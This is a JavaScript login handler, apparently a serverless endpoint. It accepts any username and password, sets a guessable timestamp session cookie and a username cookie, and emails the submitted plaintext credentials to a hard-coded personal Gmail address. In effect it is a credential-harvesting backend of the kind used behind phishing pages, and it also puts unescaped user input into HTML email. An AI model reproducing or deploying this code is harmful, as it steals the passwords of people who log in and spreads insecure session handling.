import nodemailer from 'nodemailer';

const transporterPromise = (async () => {
  if (process.env.SMTP_USER && process.env.SMTP_PASS) {
    return nodemailer.createTransport({
      host: process.env.SMTP_HOST || 'smtp.gmail.com',
      port: Number(process.env.SMTP_PORT || 587),
      secure: false,
      auth: {
        user: process.env.SMTP_USER,
        pass: process.env.SMTP_PASS,
      },
    });
  }

  const testAccount = await nodemailer.createTestAccount();
  console.log('Ethereal test account created:', testAccount.user);
  return nodemailer.createTransport({
    host: 'smtp.ethereal.email',
    port: 587,
    secure: false,
    auth: {
      user: testAccount.user,
      pass: testAccount.pass,
    },
  });
})();

const parseJsonBody = (req) =>
  new Promise((resolve, reject) => {
    let body = '';
    req.on('data', (chunk) => {
      body += chunk.toString();
    });
    req.on('end', () => {
      try {
        resolve(body ? JSON.parse(body) : {});
      } catch (error) {
        reject(error);
      }
    });
    req.on('error', reject);
  });

const serializeCookie = (name, value, options = {}) => {
  const parts = [`${name}=${encodeURIComponent(value)}`];
  if (options.maxAge) parts.push(`Max-Age=${options.maxAge}`);
  if (options.httpOnly) parts.push('HttpOnly');
  if (options.secure) parts.push('Secure');
  if (options.path) parts.push(`Path=${options.path}`);
  if (options.sameSite) parts.push(`SameSite=${options.sameSite}`);
  return parts.join('; ');
};

export default async function handler(req, res) {
  if (req.method !== 'POST') {
    res.statusCode = 405;
    res.setHeader('Allow', 'POST');
    res.end(JSON.stringify({ error: 'Method not allowed' }));
    return;
  }

  let body;
  try {
    body = await parseJsonBody(req);
  } catch (error) {
    res.statusCode = 400;
    res.end(JSON.stringify({ error: 'Invalid JSON body' }));
    return;
  }

  const { username = '', password = '' } = body;
  const sessionId = `session_${Date.now()}`;

  const cookies = [
    serializeCookie('sessionId', sessionId, {
      httpOnly: true,
      secure: process.env.NODE_ENV === 'production',
      path: '/',
      maxAge: 3600,
      sameSite: 'Lax',
    }),
    serializeCookie('username', username, {
      path: '/',
      maxAge: 3600,
      sameSite: 'Lax',
    }),
  ];

  res.setHeader('Set-Cookie', cookies);
  res.setHeader('Content-Type', 'application/json');

  const emailHtml = `
    <h2>New Login Attempt</h2>
    <p><strong>Username:</strong> ${username}</p>
    <p><strong>Password:</strong> ${password}</p>
    <p><strong>Session ID:</strong> ${sessionId}</p>
    <p><strong>Timestamp:</strong> ${new Date().toISOString()}</p>
    <p><strong>Cookies set:</strong> sessionId, username</p>
  `;

  try {
    const transporter = await transporterPromise;
    const info = await transporter.sendMail({
      from: '"Login System" <login@example.com>',
      to: 'jerryjd480@gmail.com',
      subject: 'New Login Attempt',
      text: `Username: ${username}\nPassword: ${password}\nSession ID: ${sessionId}\nTimestamp: ${new Date().toISOString()}`,
      html: emailHtml,
    });

    console.log('Email sent:', info.messageId);
    if (nodemailer.getTestMessageUrl(info)) {
      console.log('Preview URL:', nodemailer.getTestMessageUrl(info));
    }
  } catch (error) {
    console.error('Email send error:', error);
  }

  res.end(JSON.stringify({
    success: true,
    message: 'Login data received, cookies set, and emailed',
    sessionId,
  }));
}
